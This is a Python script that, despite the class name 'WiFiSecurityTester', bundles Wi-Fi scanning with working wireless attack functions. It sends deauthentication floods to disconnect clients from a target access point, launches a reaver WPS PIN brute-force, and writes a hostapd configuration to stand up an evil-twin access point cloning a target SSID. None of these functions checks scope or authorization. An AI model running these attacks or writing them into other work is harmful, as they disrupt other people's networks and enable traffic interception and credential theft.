#!/usr/bin/env python3
import subprocess
import time
import json
import platform as platform_module
import os
from scapy.all import *
from scapy.layers.dot11 import Dot11, Dot11Beacon, Dot11Elt
import threading

class WiFiSecurityTester:
    def __init__(self):
        self.interface = None
        self.monitor_mode = False
        self.networks = {}
        self.clients = {}
        self.scanning = False
        self.os_type = platform_module.system()
        
    def get_available_interfaces(self):
        """Get available wireless interfaces"""
        interfaces = []
        
        if self.os_type == "Darwin":  # macOS
            try:
                # Get network interfaces on macOS
                result = subprocess.run(['networksetup', '-listallhardwareports'], 
                                      capture_output=True, text=True)
                lines = result.stdout.split('\n')
                for i, line in enumerate(lines):
                    if 'Wi-Fi' in line and i + 1 < len(lines):
                        device_line = lines[i + 1]
                        if 'Device:' in device_line:
                            interface = device_line.split(':')[1].strip()
                            interfaces.append(interface)
            except Exception as e:
                print(f"[-] Interface detection error: {e}")
                # Fallback to common macOS interfaces
                interfaces = ['en0', 'en1', 'en2']
        else:
            # Linux interface detection
            try:
                result = subprocess.run(['iwconfig'], capture_output=True, text=True)
                for line in result.stdout.split('\n'):
                    if 'IEEE 802.11' in line:
                        interface = line.split()[0]
                        interfaces.append(interface)
            except:
                interfaces = ['wlan0', 'wlan1']
                
        return interfaces
        
    def set_interface(self, interface=None):
        """Set wireless interface with auto-detection"""
        if interface:
            self.interface = interface
        else:
            # Auto-detect interface
            available = self.get_available_interfaces()
            if available:
                self.interface = available[0]
                print(f"[+] Auto-detected interface: {self.interface}")
            else:
                self.interface = 'en0' if self.os_type == "Darwin" else 'wlan0'
                print(f"[+] Using default interface: {self.interface}")
                
        print(f"[+] Using interface: {self.interface}")
        
    def enable_monitor_mode(self):
        """Enable monitor mode on interface"""
        if self.os_type == "Darwin":
            print("[!] Monitor mode limited on macOS")
            print("[+] Using promiscuous mode instead")
            self.monitor_mode = True
            return True
            
        try:
            # Linux monitor mode
            subprocess.run(['sudo', 'airmon-ng', 'start', self.interface], 
                         capture_output=True)
            self.monitor_mode = True
            self.interface = f"{self.interface}mon"
            print(f"[+] Monitor mode enabled on {self.interface}")
            return True
        except Exception as e:
            print(f"[-] Monitor mode error: {e}")
            print("[+] Continuing without monitor mode")
            return False
            
    def scan_networks(self, duration=60):
        """Scan for WiFi networks"""
        print(f"[+] Scanning for networks ({duration}s)...")
        
        if self.os_type == "Darwin":
            return self._macos_wifi_scan(duration)
        else:
            return self._linux_wifi_scan(duration)
    
    def _macos_wifi_scan(self, duration=60):
        """macOS WiFi scanning using system commands"""
        print("[+] Using macOS system WiFi scan...")
        
        try:
            # Use airport utility for scanning
            airport_path = '/System/Library/PrivateFrameworks/Apple80211.framework/Versions/Current/Resources/airport'
            
            if not os.path.exists(airport_path):
                print("[!] Airport utility not found, using networksetup")
                return self._networksetup_scan()
            
            result = subprocess.run([airport_path, '-s'], 
                                  capture_output=True, text=True, timeout=duration)
            
            if result.returncode == 0:
                lines = result.stdout.strip().split('\n')[1:]  # Skip header
                
                for line in lines:
                    parts = line.split()
                    if len(parts) >= 6:
                        ssid = parts[0]
                        bssid = parts[1]
                        rssi = parts[2]
                        channel = parts[3]
                        crypto = ' '.join(parts[6:]) if len(parts) > 6 else 'Open'
                        
                        self.networks[bssid] = {
                            'ssid': ssid,
                            'bssid': bssid,
                            'channel': channel,
                            'crypto': crypto,
                            'signal': int(rssi),
                            'clients': []
                        }
                        print(f"[+] Found: {ssid} ({bssid}) - {crypto}")
                        
        except subprocess.TimeoutExpired:
            print("[+] Scan timeout reached")
        except Exception as e:
            print(f"[-] macOS WiFi scan error: {e}")
            
        return self.networks
    
    def _networksetup_scan(self):
        """Fallback WiFi scan using networksetup"""
        try:
            result = subprocess.run(['networksetup', '-listpreferredwirelessnetworks', self.interface], 
                                  capture_output=True, text=True)
            
            if result.returncode == 0:
                lines = result.stdout.strip().split('\n')[1:]  # Skip header
                
                for i, line in enumerate(lines):
                    ssid = line.strip()
                    if ssid:
                        fake_bssid = f"00:00:00:00:00:{i:02d}"
                        self.networks[fake_bssid] = {
                            'ssid': ssid,
                            'bssid': fake_bssid,
                            'channel': 'Unknown',
                            'crypto': 'Unknown',
                            'signal': -50,
                            'clients': []
                        }
                        print(f"[+] Found: {ssid} (Known Network)")
                        
        except Exception as e:
            print(f"[-] Networksetup scan error: {e}")
            
        return self.networks
        
    def _linux_wifi_scan(self, duration=60):
        """Linux WiFi scanning using Scapy"""
        self.scanning = True
        
        def packet_handler(pkt):
            if pkt.haslayer(Dot11Beacon):
                try:
                    ssid = pkt[Dot11Elt].info.decode('utf-8', errors='ignore')
                    bssid = pkt[Dot11].addr2
                    
                    if ssid and bssid not in self.networks:
                        channel = int(ord(pkt[Dot11Elt:3].info))
                        crypto = self.get_crypto_type(pkt)
                        
                        self.networks[bssid] = {
                            'ssid': ssid,
                            'bssid': bssid,
                            'channel': channel,
                            'crypto': crypto,
                            'signal': pkt.dBm_AntSignal if hasattr(pkt, 'dBm_AntSignal') else -50,
                            'clients': []
                        }
                        print(f"[+] Found: {ssid} ({bssid}) - {crypto}")
                except Exception as e:
                    pass  # Skip malformed packets
        
        try:
            sniff(iface=self.interface, prn=packet_handler, timeout=duration)
        except Exception as e:
            print(f"[-] Packet capture error: {e}")
            print("[+] Trying alternative scan method...")
            return self._alternative_scan()
            
        self.scanning = False
        return self.networks
        
    def _alternative_scan(self):
        """Alternative scanning using system commands"""
        try:
            if self.os_type == "Darwin":
                return self._macos_wifi_scan(30)
            else:
                # Use iwlist on Linux
                result = subprocess.run(['sudo', 'iwlist', self.interface, 'scan'], 
                                      capture_output=True, text=True)
                # Parse iwlist output (simplified)
                print("[+] Using iwlist scan results")
                return self.networks
        except Exception as e:
            print(f"[-] Alternative scan error: {e}")
            return self.networks
        
    def get_crypto_type(self, pkt):
        """Determine encryption type"""
        try:
            cap = pkt.sprintf("{Dot11Beacon:%Dot11Beacon.cap%}")
            
            if 'privacy' in cap:
                if pkt.haslayer(Dot11Elt):
                    for elt in pkt[Dot11Elt]:
                        if elt.ID == 48:  # RSN
                            return "WPA2"
                        elif elt.ID == 221 and elt.info.startswith(b'\x00P\xf2\x01'):
                            return "WPA"
                    return "WEP"
            return "Open"
        except:
            return "Unknown"
        
    def deauth_attack(self, target_bssid, client_mac=None, count=10):
        """Perform deauthentication attack"""
        if self.os_type == "Darwin":
            print("[!] Deauth attacks not supported on macOS")
            print("[+] This feature requires Linux with monitor mode")
            return
            
        print(f"[+] Deauth attack on {target_bssid}")
        
        try:
            if client_mac:
                # Target specific client
                pkt = RadioTap() / Dot11(addr1=client_mac, addr2=target_bssid, addr3=target_bssid) / Dot11Deauth()
            else:
                # Broadcast deauth
                pkt = RadioTap() / Dot11(addr1="ff:ff:ff:ff:ff:ff", addr2=target_bssid, addr3=target_bssid) / Dot11Deauth()
                
            for i in range(count):
                sendp(pkt, iface=self.interface, verbose=False)
                time.sleep(0.1)
                
            print(f"[+] Sent {count} deauth packets")
        except Exception as e:
            print(f"[-] Deauth attack error: {e}")
        
    def wps_attack(self, target_bssid):
        """WPS PIN attack using reaver"""
        if self.os_type == "Darwin":
            print("[!] WPS attacks not supported on macOS")
            return None
            
        print(f"[+] Starting WPS attack on {target_bssid}")
        
        cmd = ['sudo', 'reaver', '-i', self.interface, '-b', target_bssid, '-vv']
        
        try:
            process = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            return process
        except Exception as e:
            print(f"[-] WPS attack error: {e}")
            
    def evil_twin_attack(self, target_ssid, interface='en1'):
        """Create evil twin access point"""
        if self.os_type == "Darwin":
            print("[!] Evil twin attacks limited on macOS")
            print("[+] Consider using Linux for full functionality")
            return
            
        print(f"[+] Creating evil twin: {target_ssid}")
        
        # Create hostapd config
        config = f"""
interface={interface}
driver=nl80211
ssid={target_ssid}
hw_mode=g
channel=6
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
wpa=2
wpa_passphrase=password123
wpa_key_mgmt=WPA-PSK
wpa_pairwise=TKIP
rsn_pairwise=CCMP
"""
        
        with open('/tmp/hostapd.conf', 'w') as f:
            f.write(config)
            
        # Start hostapd
        try:
            subprocess.Popen(['sudo', 'hostapd', '/tmp/hostapd.conf'])
            print(f"[+] Evil twin '{target_ssid}' started")
        except Exception as e:
            print(f"[-] Evil twin error: {e}")
